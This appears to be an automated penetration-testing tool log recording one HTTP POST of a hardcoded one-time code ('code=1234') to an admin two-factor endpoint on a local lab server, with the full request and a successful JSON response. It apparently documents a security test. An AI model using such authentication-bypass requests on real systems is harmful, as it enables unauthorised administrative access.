# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-4-1
- **Identifier**: post_admin_2fa_hardcoded_otp
- **Call ID**: 3JTst18dhqx2Th9r0VQZtGDZEgE

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
method: POST
post-params: code=1234
redirect-times: 0
show-request: "yes"
timeout: 10
url: http://127.0.0.1:5003/admin/2fa
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:5003/admin/2fa)
[info] request packet (256 bytes):
POST /admin/2fa HTTP/1.1
Host: 127.0.0.1:5003
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 9

code=1234
[info] remote 127.0.0.1:5003 is open
[info] dns: 132ns, connect: 172.042µs, server: 2.6772ms, total: 13.499479ms
[info] response: HTTP/1.1 200 OK (body size: 57)
[info] request packet [size:256] saved to /home/djx/yakit-projects/temp/http-request-1603866312.txt
[info] response packet [size:222] saved to /home/djx/yakit-projects/temp/http-response-2039059517.txt
[info] response packet (222 bytes):
HTTP/1.1 200 OK
Server: Werkzeug/3.0.3 Python/3.8.17
Date: Fri, 04 Dec 2026 01:56:43 GMT
Content-Type: application/json
Connection: close
Content-Length: 57

{
  "message": "",
  "redirect": "",
  "success": true
}

``````````

## STDERR

(empty)
